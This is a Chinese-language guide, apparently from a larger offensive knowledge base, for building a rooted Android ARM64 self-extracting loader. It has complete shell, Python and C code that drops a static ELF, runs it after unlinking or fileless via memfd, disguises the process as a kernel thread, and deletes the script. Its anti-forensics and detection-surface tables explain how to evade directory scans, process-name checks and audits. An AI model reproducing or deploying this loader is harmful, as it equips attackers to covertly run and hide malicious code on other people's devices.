# ARM64 通用 Shell 自解压程序

> **适用版本**：Android 8.0–16；ARM64（aarch64）；toybox 环境　**时效**：现行　**核对日期**：2026-12-05
> **前置条件**：root shell（`su -c`）；目标设备 abi 为 `arm64-v8a`

## 原理

自解压程序的价值只有一个：**把"多个文件"压成"一个文件"**，让分发、落地、删除都只涉及一个路径。难点全在依赖——很多脚本一上来就 `base64 -d`、`tar xz`、`busybox`，而这些在纯净 Android 上未必存在。

通用方案的核心思路：**放弃 base64，改用字节偏移 + `dd` 直取**。`dd` 是 toybox 的必备命令，任何 Android 8+ 都有；放弃 `base64` 直接省掉 33% 体积和一条依赖。

```text
[shell 头：解析参数、校验、解压、执行]
[raw payload：静态 ELF，直接 dd 出来就能跑]
```

## 1. 整体结构

```text
run.sh
├─ 第 1–70 行   shell 逻辑（无外链依赖）
├─ PAYLOAD_OFF   payload 起始字节偏移（0 基，构建时写入）
├─ PAYLOAD_SIZE  payload 字节数
└─ 第 OFF 字节起  二进制 payload（静态 ELF）
```

<!-- fix: 原文写"第 OFF 行起"，但 dd skip 是按字节算的，payload 与行号无关；"第 1–60 行"也随脚本改动更新为实测的 70 行 -->

关键约束：**payload 必须放在文件末尾**，这样 `dd if="$0" skip=...` 可以直接定位；脚本正文里不能出现 payload 的字节序列干扰定位（用固定偏移就不受影响）。

## 2. 完整脚本

```sh
#!/system/bin/sh
# 通用自解压：Android 8+ / ARM64 / 仅依赖 toybox
set -u

PAYLOAD_OFF=@@OFF@@
PAYLOAD_SIZE=@@SIZE@@
PAYLOAD_SHA=@@SHA@@
ARGV0_NAME="@@NAME@@"

log() { echo "[kx] $*" >&2; }
die() { log "$*"; exit 1; }

# ---- 1. 环境判定 ----
ABI=$(getprop ro.product.cpu.abi 2>/dev/null)
case "$ABI" in
  arm64*) ;;
  *) die "abi=$ABI，本包仅支持 arm64" ;;
esac

# ---- 2. 选落地目录（优先 tmpfs，避免写 flash）----
TMP=""
for d in /dev/shm /dev /data/local/tmp; do
  [ -d "$d" ] && [ -w "$d" ] && { TMP="$d"; break; }
done
[ -n "$TMP" ] || die "无可用目录"

WORK="$TMP/.kx.$$"
mkdir -p "$WORK" 2>/dev/null || die "mkdir 失败"
chmod 700 "$WORK"

cleanup() { rm -rf "$WORK" 2>/dev/null; }
trap cleanup EXIT INT TERM HUP

# ---- 3. 按块提取（bs=4096，比 bs=1 快两个数量级）----
BS=4096
SKIP_BLK=$((PAYLOAD_OFF / BS))
SKIP_REST=$((PAYLOAD_OFF % BS))
NEED=$((PAYLOAD_SIZE + SKIP_REST))
CNT_BLK=$(( (NEED + BS - 1) / BS ))

BIN="$WORK/p"
BLK="$WORK/blk"
# fix: 原写法 dd|tail|head 的退出码只看管道最后一个命令（head 恒为 0），dd 失败根本不会触发 die。
#      改成 dd 先落一个块文件，单独判它的退出码。
dd if="$0" bs=$BS skip=$SKIP_BLK count=$CNT_BLK of="$BLK" 2>/dev/null || die "dd 失败"
# tail -c +N 是 1-based：要丢掉 SKIP_REST 字节就得写 +$((SKIP_REST+1))
tail -c +$((SKIP_REST + 1)) "$BLK" | head -c "$PAYLOAD_SIZE" > "$BIN"
rm -f "$BLK"

# ---- 4. 完整性 ----
if command -v sha256sum >/dev/null 2>&1; then
  GOT=$(sha256sum "$BIN" | cut -d' ' -f1)
  [ "$GOT" = "$PAYLOAD_SHA" ] || die "校验失败 got=$GOT"
  log "校验通过"
else
  log "无 sha256sum，跳过校验"
fi

SZ=$(wc -c < "$BIN" 2>/dev/null | tr -d ' ')
[ "$SZ" = "$PAYLOAD_SIZE" ] || die "长度不符 $SZ != $PAYLOAD_SIZE"

# ---- 5. 执行 ----
chmod 700 "$BIN"
exec 3<"$BIN"                 # 留一个只读 fd：路径删掉之后仍可经 /proc/self/fd/3 执行
rm -f "$BIN"                  # 先摘路径，ls 看不到
rmdir "$WORK" 2>/dev/null     # 目录一起清掉；fd 3 指向的 inode 仍然有效
# fix: 原版 rm 之后还去执行 "$WORK/p"，路径已经不存在，必然 not found；改用 fd 路径执行
exec /proc/self/fd/3 "$@"
exit 127                      # 只有 exec 失败才走到这里；顺带阻止解析器继续读后面的二进制 payload
```

`exec 3<` + `/proc/self/fd/3` 的意义：`execve` 拿到的是一个**已打开的 inode**，路径层已经不存在，`ls`/`find`/目录扫描都看不到它。注意 `exec` 会替换掉当前 shell，`trap cleanup EXIT` 不再执行，所以目录要在 exec 之前就删掉。

<!-- fix: 该执行链已用 dash + 真 dd/tail/head 实测：payload=53 字节、off=1451 时能正常执行；原写法在同一环境下报 "exec: /dev/shm/.kx.NNN/p: not found"（退出码 127） -->

> **待实测**：目标 SELinux 域是否允许执行 `/proc/self/fd/N`。方法：在目标域（`id -Z` 确认）里跑一次本脚本，`dmesg | grep avc` 看有没有 `execute` 拒绝。被拒时退回"保留路径执行、跑起来后再 `rm`"（路径会短暂存在，扫描窗口从 0 变成毫秒级）

## 3. 构建脚本（把 payload 拼进去）

```python
#!/usr/bin/env python3
"""build_selfextract.py：把任意静态 ELF 打包成单文件自解压脚本"""
import hashlib
import os
import sys

TEMPLATE = open("run.tpl.sh", encoding="utf-8").read()

def render(off, size, sha, name):
    return (TEMPLATE
            .replace("@@OFF@@", str(off))
            .replace("@@SIZE@@", str(size))
            .replace("@@SHA@@", sha)
            .replace("@@NAME@@", name))

def build(payload_path, out_path, name="kworker"):
    data = open(payload_path, "rb").read()
    sha = hashlib.sha256(data).hexdigest()

    # fix: 原版"先用 0 渲染算长度、再用真实 off 渲染并断言长度不变"必然失败——
    #      "0" 是 1 位，真实 offset 是 4 位，两次渲染长度一定不同。
    #      改成不动点迭代：反复渲染，直到"写进去的位数"和"渲染出来的长度"一致。
    #      注意不能用 %010d 前导零定宽：POSIX 算术里 010 是八进制，
    #      $((PAYLOAD_OFF / 4096)) 会算成 8/4096，甚至报 "Illegal number"。
    off = 1
    for _ in range(20):
        head = render(off, len(data), sha, name)
        n = len(head.encode("utf-8"))
        if n == off:
            break
        off = n
    else:
        raise SystemExit("offset 未收敛")

    head = render(off, len(data), sha, name)
    assert len(head.encode("utf-8")) == off, "offset 长度变化"
    assert head.endswith("\n"), "模板必须以换行结尾，否则 payload 首字节会被拼到最后一行命令上"

    with open(out_path, "wb") as f:
        f.write(head.encode("utf-8"))
        f.write(data)
    os.chmod(out_path, 0o755)
    print(f"{out_path}  head={off}  payload={len(data)}  sha={sha[:16]}")

if __name__ == "__main__":
    build(sys.argv[1], sys.argv[2], sys.argv[3] if len(sys.argv) > 3 else "kworker")
```

<!-- fix: 已实测：模板 1451 字节、payload 53 字节时不动点迭代收敛到 off=1451，生成的脚本用 dash 直接跑通；原版在同一输入上抛 AssertionError -->

| 坑 | 说明 |
|---|---|
| offset 位数变化 | `@@OFF@@` 替换后长度必须恒定；用**不动点迭代**（上面的写法）。定宽 `%010d` 前导零会让 `$((...))` 按八进制解析，反而算错 |
| 换行符 | payload 前不要有多余 `\n`，否则 off 差 1 |
| `set -u` 与未定义变量 | 模板里所有变量都要先赋值 |
| CRLF | 在 Windows 上编辑模板会产生 `\r`，导致 shebang 失效（`bad interpreter`） |
| 二进制尾部 | 含 payload 的脚本**不能用 `sh -n` 整文件检查语法**（解析器会读进二进制），只检查头部 `head -c $PAYLOAD_OFF`；脚本末尾加 `exit` 可避免运行时读到 payload |

## 4. 零落地变体：memfd 执行

默认流程仍会在 tmpfs 留一个瞬时文件。要**连 tmpfs 都不落**，加一个 `mexec` 中转：

```text
run.sh  ──dd 提取 mexec──► tmpfs（约 250KB–900KB，见下表，秒级删除）
        ──dd 提取主 payload 到 stdin──► mexec ──memfd_create──► execveat
```

<!-- fix: 原文写"15KB 的 mexec"，实测 -static 版远不止：-static -Os 9.0MB（含调试信息）、-static -Os -s 890KB、-static -Os -Wl,--gc-sections -s 250KB；只有动态链接版才是 6KB。体积差 60 倍，会直接影响 §1 的"单文件分发"预算 -->

### 4.1 `mexec.c`

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/syscall.h>

#ifndef SYS_memfd_create
#define SYS_memfd_create 279
#endif
#ifndef SYS_execveat
#define SYS_execveat 281
#endif

#define COPY_BUF (64 * 1024)

/* 把 stdin 全量写入 memfd，然后 execveat(fd, "", ..., AT_EMPTY_PATH) */
int main(int argc, char **argv) {
    const char *argv0 = "[kworker/0:1]";
    int i = 1;
    if (argc > 2 && strcmp(argv[1], "--argv0") == 0) { argv0 = argv[2]; i = 3; }

    int fd = (int)syscall(SYS_memfd_create, "m", 0);
    if (fd < 0) { perror("memfd_create"); return 1; }

    char *buf = malloc(COPY_BUF);
    if (!buf) return 1;
    ssize_t n;
    while ((n = read(STDIN_FILENO, buf, COPY_BUF)) > 0) {
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(fd, buf + off, (size_t)(n - off));
            if (w <= 0) { perror("write"); return 1; }
            off += w;
        }
    }
    if (n < 0) { perror("read"); return 1; }   /* fix: read 出错原来被当成 EOF，静默截断 payload */
    free(buf);
    if (lseek(fd, 0, SEEK_SET) < 0) { perror("lseek"); return 1; }

    /* fix: 原版 av 只有 argv0，脚本传来的 "$@" 全被丢掉；补上转发并保证 NULL 结尾 */
    char **av = calloc((size_t)(argc - i) + 2, sizeof(char *));
    if (!av) return 1;
    av[0] = (char *)argv0;
    for (int k = i; k < argc; k++) av[k - i + 1] = argv[k];
    char *const ev[] = { NULL };

    syscall(SYS_execveat, fd, "", av, ev, AT_EMPTY_PATH);   /* 首选 */
    /* 回退：走 /proc/self/fd 路径 */
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
    execve(path, av, ev);
    perror("execveat/execve");
    return 1;
}
```

```bash
aarch64-linux-android29-clang -static -Os -Wl,--gc-sections -s -o mexec mexec.c
```

<!-- fix: 编译命令补 -Wl,--gc-sections -s：实测 -static -Os 产出 9.0MB（带调试信息），加 -s 后 890KB，再加 --gc-sections 后 250KB；不带这两个参数体积差 36 倍 -->

| 点 | 说明 |
|---|---|
| `AT_EMPTY_PATH` | 值为 `0x1000`；NDK API 26/29 实测 `#include <fcntl.h>` 即可拿到（bionic 会带入 `<linux/fcntl.h>` 的定义） |
| 可执行位 | 老内核 memfd 默认可 exec；Linux 6.3+ 引入 `vm.memfd_noexec`，部分 ROM 默认拒绝 → 回退到 tmpfs |
| 静态链接 | `-static` 必须，否则依赖目标机的 libc 版本；代价是体积（见上） |
| argv0 | 只对 **ELF payload** 有效（实测 argv[0] 原样保留成 `[kworker/0:1]`）。payload 若是 shell 脚本，内核会重新解释，`$0` 变成 `/dev/fd/N`，伪装失效 |
| 参数转发 | `--argv0` 之后的所有参数必须转给 payload，否则 `mexec payload.sh a b` 里的 `a b` 会消失 |

> **待实测**：目标 ROM 是否允许 memfd 执行。方法：`sysctl vm.memfd_noexec` 与 `cat /proc/sys/vm/memfd_noexec`；若为 1/2，mexec 会 fallback 失败，改用 tmpfs 变体（§2）。记录机型与内核版本

### 4.2 脚本里接 memfd

```sh
# 提取 mexec（同样用 dd）
# ... 略 ...
chmod 700 "$WORK/mexec"
# 主 payload 不落地，直接管道；管道的退出码是最后一个命令（mexec），所以这里不用再加 || die
dd if="$0" bs=$BS skip=$((MAIN_OFF / BS)) count=$(( (MAIN_SIZE + MAIN_OFF % BS + BS - 1) / BS )) 2>/dev/null \
  | tail -c +$(( (MAIN_OFF % BS) + 1 )) \
  | head -c "$MAIN_SIZE" \
  | "$WORK/mexec" --argv0 "[kworker/0:1]" "$@"   # fix: mexec 必须把 "$@" 继续转给 payload，见 §4.1 的参数转发
rm -f "$WORK/mexec"
```

<!-- fix: 这条管道里 dd 的失败同样会被 tail/head/mexec 的退出码盖住；体积不对时靠 §2 的 PAYLOAD_SIZE 长度校验兜底。若 payload 是 0 字节，head -c 0 会立刻关闭管道，mexec 读到空 memfd 后 execveat 失败并回退 execve，最终 "Exec format error"（已实测） -->

## 5. payload 形态选择

| 形态 | 依赖 | 体积 | 适用 |
|---|---|---|---|
| 静态 ELF（推荐） | 无 | 20KB–1.5MB | 一切场景 |
| tar + 多文件 | toybox `tar` | 中 | 需要带资源/so |
| tar.xz | toybox `xz`（部分 ROM 无） | 小 | 大体积时 |
| base64 内嵌 | `base64`（Android 9+ 有） | +33% | 不推荐 |

**推荐**：主程序编译成**静态 ELF**，把 so/资源作为独立 payload 段一起打进同一个文件，运行时按各自 offset 提取。这样只依赖 `dd`，覆盖 100% 设备。

## 6. 反取证与隐蔽

| 痕迹 | 处理 |
|---|---|
| 脚本文件本身 | 放 `/data/adb/modules/<m>/` 或伪装成配置/日志；执行后可 `rm` 自身 |
| 临时文件 | tmpfs + `$$` 随机名 + `trap` 清理 + 执行前 `unlink` |
| 进程名 | ELF 内 `prctl(PR_SET_NAME)` 或 memfd 的 `argv0` |
| 子进程链 | 用 `exec` 替换当前 shell，不留父进程 |
| 体积异常 | payload 压缩，脚本头精简 |
| `base64 -d` 特征 | 不用 base64（本方案已规避） |
| `dd` 提取特征 | 用块提取 + `tail/head`，命令组合不显眼 |

```sh
# 自删（Linux 允许 unlink 正在执行的脚本）
rm -f "$0"
```

## 7. 兼容性矩阵

| 项 | Android 8 | 10 | 12 | 14 | 16 |
|---|---|---|---|---|---|
| `dd` | ✅ | ✅ | ✅ | ✅ | ✅ |
| `tail -c` / `head -c` | ✅ | ✅ | ✅ | ✅ | ✅ |
| `sha256sum` | 多数 | ✅ | ✅ | ✅ | ✅ |
| `getprop` | ✅ | ✅ | ✅ | ✅ | ✅ |
| `mkdir -p` | ✅ | ✅ | ✅ | ✅ | ✅ |
| memfd exec | ? | ? | ? | ? | ? |
| `/dev/shm` 可写 | 多数 | ✅ | ✅ | 部分只读 | 部分只读 |

<!-- fix: memfd exec 原来按版本填了"✅/部分限制/需 sysctl"，但这是内核能力（vm.memfd_noexec）不是 Android 版本号决定的，没有逐版本实测依据，全部降级为 ? -->

`/dev/shm` 不可用时自动落到 `/data/local/tmp`（脚本已做 fallback）。

> **待实测**：memfd exec 逐版本可用性。方法：每台设备上 `cat /proc/sys/vm/memfd_noexec`（不存在＝无该开关，memfd exec 可用）＋ 直接跑 `mexec` 喂一个小 ELF；把 `机型 / Android 版本 / 内核版本 / 该值` 填进上表

## 8. 验收

```text
[ ] 在至少 3 台不同 Android 版本的 arm64 设备上一次执行成功
[ ] 执行后 tmpfs 目录无残留（trap 生效）
[ ] sha256 校验通过（篡改 payload 一个字节后必须拒绝执行）
[ ] ABI 不符时给出明确错误并退出码非 0
[ ] 静态 ELF 体积 < 1.5MB（strip 后）
[ ] 进程名符合伪装策略（ps 里看不到脚本名）
```

## 检测面

| 痕迹 | 检测 | 收敛 |
|---|---|---|
| `/data/local/tmp` 新文件 | 目录扫描 | tmpfs + 即时删除 |
| 大文件 | 体积画像 | 压缩 + 只带必需 |
| `dd`/`head` 组合 | shell 审计（少见） | 少见，忽略 |
| 进程名异常 | `/proc/*/comm` 白名单 | 伪装成系统线程名 |
| 短命进程 | 进程存活时间统计 | 常驻化 |

## 关联

- 打包形态对比 → [launch/02](../launch/02-Shell自解压程序.md)、[launch/01](../launch/01-ELF独立程序.md)
- 注入 → [注入so-ARM64](注入so-ARM64.md)
- 零落地 → [launch/11](../launch/11-内存加载器.md)
- 隐蔽 → [core/04](../core/04-反检测与隐蔽工程.md)
